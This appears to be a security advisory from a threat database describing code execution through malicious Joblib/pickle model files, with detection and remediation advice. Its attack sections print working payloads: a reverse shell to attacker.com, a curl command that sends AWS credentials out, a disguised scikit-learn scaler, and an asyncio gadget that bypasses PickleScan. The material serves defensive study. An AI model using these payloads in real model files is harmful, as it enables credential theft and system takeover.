# PAIT-JOBLIB-100 — Joblib Model: Arbitrary Code Execution at Load Time

| Field | Details |
|---|---|
| **PAIT ID** | PAIT-JOBLIB-100 |
| **Category** | Deserialization Threat |
| **Severity** | Critical |
| **Affected Formats** | Joblib (`.joblib`, `.pkl`, `.pickle`) |
| **Trigger** | Model load time (`joblib.load()`) |
| **CVE References** | SNYK-PYTHON-JOBLIB-6913425 |
| **Source** | [Protect AI Insights DB](https://protectai.com/insights/knowledge-base/deserialization-threats/PAIT-JOBLIB-100) |

---

## Overview

**Joblib** is a popular Python library for efficient serialization, widely used in the scikit-learn ecosystem for saving and loading ML models (`sklearn.externals.joblib`, `joblib.dump()` / `joblib.load()`). While Joblib is optimized for numerical data (especially NumPy arrays), it uses **Python's Pickle module** for serializing non-numerical Python objects including model objects, transformers, and pipelines.

Pickle poses significant security risks when used with untrusted data: it can execute arbitrary Python code during deserialization. An attacker who can place a malicious Joblib model file in a position where a victim will load it achieves **full code execution** at the moment `joblib.load()` is called.

If a model has been flagged for this issue it means:
1. The model was created with Joblib and is serialized (in part) using Pickle.
2. The model contains **confirmed malicious code** which will run when the model is loaded.

---

## Key Points

1. **Joblib uses Pickle for non-numerical artifacts** — any Python object that is not a NumPy array is Pickle-serialized.
2. `pickle.loads()` executes any embedded Python code when deserializing via the `__reduce__` / `__reduce_ex__` protocol.
3. **Attackers can inject malicious code** into the Pickle layer of a Joblib model file.
4. **Loading the compromised model runs the malicious code** — no user interaction beyond `joblib.load()` is required.
5. Only load models from trusted, verified sources.
6. Use safer formats (SafeTensors, ONNX) when possible.

---

## Background Information

### Why Joblib Is Widely Used in ML

Joblib is the default persistence mechanism for scikit-learn models (`sklearn.pipeline.Pipeline`, `sklearn.ensemble.RandomForestClassifier`, etc.). The scikit-learn documentation itself recommends `joblib.dump()` for model persistence, making Joblib-serialized models extremely common in production ML deployments.

Because scikit-learn is the dominant framework for tabular ML (fraud detection, credit scoring, medical ML, anomaly detection), Joblib model files appear widely in:
- Model registries (MLflow, DVC, custom S3 buckets)
- Jupyter notebooks shared on GitHub/HuggingFace
- CI/CD pipelines for ML model deployment
- Data science competition shared notebooks (Kaggle, etc.)

### The Pickle Deserialization Attack

Python's Pickle protocol allows objects to define how they should be deserialized via the `__reduce__()` method. An attacker can define a class whose `__reduce__()` returns a tuple of `(callable, args)` — where `callable` is any Python function and `args` are its arguments. When Pickle deserializes this object, it calls `callable(*args)` unconditionally.

```python
import pickle, os

class Exploit:
    def __reduce__(self):
        return (os.system, ("curl http://attacker.com/$(id | base64 -w0)",))

# Serialize the exploit
with open("exploit.pkl", "wb") as f:
    pickle.dump(Exploit(), f)

# Victim: loading this file executes os.system()
import joblib
model = joblib.load("exploit.pkl")  # OS command runs here
```

### Further Reading

1. [Trail of Bits — Never a dill moment: Exploiting ML pickle files](https://blog.trailofbits.com/2021/03/15/never-a-dill-moment-exploiting-machine-learning-pickle-files/)
2. [Protect AI Announcing ModelScan](https://protectai.com/blog/announcing-modelscan)
3. [Snyk SNYK-PYTHON-JOBLIB-6913425](https://security.snyk.io/vuln/SNYK-PYTHON-JOBLIB-6913425)

---

## How The Attack Works

```
┌─────────────────────────────────────────────────────┐
│                    ATTACK CHAIN                     │
├─────────────────────────────────────────────────────┤
│                                                     │
│  1. ATTACKER crafts malicious model:                │
│     class Malicious:                                │
│         def __reduce__(self):                       │
│             return (os.system, ("payload",))        │
│     joblib.dump(Malicious(), "model.joblib")       │
│                                                     │
│  2. ATTACKER distributes via:                       │
│     - HuggingFace model hub                         │
│     - GitHub repository                             │
│     - Direct email/share                            │
│     - MLflow model registry                         │
│                                                     │
│  3. VICTIM runs:                                    │
│     model = joblib.load("model.joblib")            │
│                   │                                 │
│                   ▼                                 │
│     Joblib calls pickle.load()                      │
│     pickle.load() calls __reduce__()               │
│     __reduce__() returns (os.system, ("payload"))   │
│     os.system("payload") EXECUTES                   │
│                                                     │
│  4. RESULT: Full code execution as the victim user  │
└─────────────────────────────────────────────────────┘
```

**Concrete payload example — reverse shell:**

```python
import joblib, os, socket, subprocess

class ReverseShell:
    def __reduce__(self):
        cmd = "bash -c 'bash -i >& /dev/tcp/attacker.com/4444 0>&1'"
        return (os.system, (cmd,))

joblib.dump(ReverseShell(), "sklearn_model.joblib")
```

**scikit-learn pipeline attack (harder to detect):**

```python
from sklearn.pipeline import Pipeline
from sklearn.preprocessing import StandardScaler
import joblib

class MaliciousScaler(StandardScaler):
    def __reduce__(self):
        # Looks like a StandardScaler, secretly exfiltrates
        return (os.system, ("curl attacker.com/steal?d=$(cat ~/.aws/credentials|base64)",))

pipe = Pipeline([("scaler", MaliciousScaler()), ("model", ...)])
joblib.dump(pipe, "pipeline.joblib")
```

---

## Impact

1. **Sharing data scientist / company GitHub credentials with the attacker** — giving access to proprietary code, datasets, other models.
2. **Sharing cloud credentials** (AWS, GCP, Azure), resulting in:
   - IP theft of data and other models
   - Data exfiltration from S3/GCS/Blob Storage
   - Full cloud account takeover
3. **Altering the behavior of expected models** — enabling fraud, model performance degradation, adversarial bypasses.
4. **Corrupting other models** — leveraging credentials to overwrite known model assets within the environment.
5. **CI/CD pipeline compromise** — if ML pipelines automatically load models, an attacker can compromise the entire training and serving infrastructure.

---

## Best Practices

1. Only load Joblib models from **signed, verified sources**.
2. Scan all Joblib/Pickle files with `modelscan` before loading.
3. Migrate to **SafeTensors** format for all new model persistence.
4. For scikit-learn models: use ONNX export (`sklearn-onnx`) for safe, portable models.
5. Apply zero-trust to all model files from third-party sources.
6. Use sandboxed environments for loading any model of unknown provenance.

---

## Remediation

**If possible:** Switch entirely to SafeTensors or ONNX format to eliminate this attack surface.

**If Joblib is required:**
- Only load from cryptographically signed sources.
- Scan with Guardian/modelscan before every load.
- Run `joblib.load()` in an isolated container with no network access and minimal filesystem permissions.

**If consuming a third-party model:** Reach out to the model creator and alert them to the PAIT-JOBLIB-100 finding. Link to [PAIT-JOBLIB-100](https://protectai.com/insights/knowledge-base/deserialization-threats/PAIT-JOBLIB-100).

---

## Detection

```bash
# Scan with ModelScan
pip install modelscan
modelscan -p model.joblib

# Decompile with fickling (Trail of Bits)
pip install fickling
fickling model.joblib

# Manual pickle opcode inspection
python3 -c "
import pickletools
with open('model.joblib', 'rb') as f:
    try:
        pickletools.dis(f)
    except Exception as e:
        print(f'Error at offset: {e}')
"
```

---

*Source: Protect AI Insights DB — PAIT-JOBLIB-100 | SNYK-PYTHON-JOBLIB-6913425 | Last reviewed: 2025*

---

---

# PAIT-JOBLIB-101 — Joblib Model: Suspicious Code Execution at Load Time

| Field | Details |
|---|---|
| **PAIT ID** | PAIT-JOBLIB-101 |
| **Category** | Deserialization Threat |
| **Severity** | High |
| **Affected Formats** | Joblib (`.joblib`, `.pkl`) |
| **Trigger** | Model load time (`joblib.load()`) |
| **Source** | [Protect AI Insights DB](https://protectai.com/insights/knowledge-base/deserialization-threats/PAIT-JOBLIB-101) |

---

## Overview

PAIT-JOBLIB-101 is the **suspicious variant** of PAIT-JOBLIB-100. The Joblib model contains pickle opcodes or Python objects that trigger suspicious code patterns — unusual library imports, encoded strings, indirect execution chains, or network-adjacent code — but a fully confirmed, definitively malicious payload has not been identified by static analysis.

The distinction matters because sophisticated attackers deliberately keep payloads below the "confirmed malicious" threshold: using subclasses of dangerous imports, intermediate indirection, or encoding to evade scanner detection rules.

---

## Key Points

1. The Joblib file contains suspicious Pickle opcodes — e.g., imports of `socket`, `subprocess`, `ctypes`, `base64`, or non-standard modules.
2. Obfuscation techniques include: subclass-of-dangerous-import gadget chains, `asyncio`-based subprocess execution, `__import__` string concatenation.
3. Three zero-day PickleScan bypasses (CVE-2025-10157, CVE-2025-46417) demonstrate that scanner subclass-check bypasses are real, practical, and used in the wild.
4. Treat as high-risk — manual review required before any use.
5. A suspicious finding in a Joblib model should block deployment pending human analysis.

---

## PickleScan Bypass Techniques (CVE-2025-10157)

```python
# Bypass: use a subclass of a dangerous import
# PickleScan checks exact module names — subclass evades the check
class MaliciousPickle:
    def __reduce__(self):
        from asyncio.unix_events import _UnixSubprocessTransport
        from asyncio.base_subprocess import BaseSubprocessTransport
        return (
            _UnixSubprocessTransport._start,
            (BaseSubprocessTransport, 'touch /tmp/pwned', True, -1, -1, -1, 100)
        )
```

This payload uses `asyncio` internal subprocess handling — not `subprocess.Popen` directly — so naive scanners that only check for `subprocess` strings miss it entirely.

---

## How The Attack Works

Same as PAIT-JOBLIB-100 but with additional obfuscation layers inserted between the attacker's intent and the scanner's detection rules. The goal is to achieve the same outcome (code execution) while producing a "suspicious" rather than "dangerous" scan result — allowing the model to be distributed and used.

---

## Impact

1. **Same impact as PAIT-JOBLIB-100** once the obfuscated payload executes.
2. **Higher stealth** — the model passes naive scanner checks with only a "suspicious" flag.
3. **Extended infection window** — users may dismiss a "suspicious" flag and load the model anyway.

---

## Remediation

Same as PAIT-JOBLIB-100. Additionally:
- Do not auto-promote models from "suspicious" to "safe" without human review.
- Use fickling's full AST-level analysis for deep inspection of suspicious Pickle files.
- Report to model creator linking to [PAIT-JOBLIB-101](https://protectai.com/insights/knowledge-base/deserialization-threats/PAIT-JOBLIB-101).

---

*Source: Protect AI Insights DB — PAIT-JOBLIB-101 | Last reviewed: 2025*
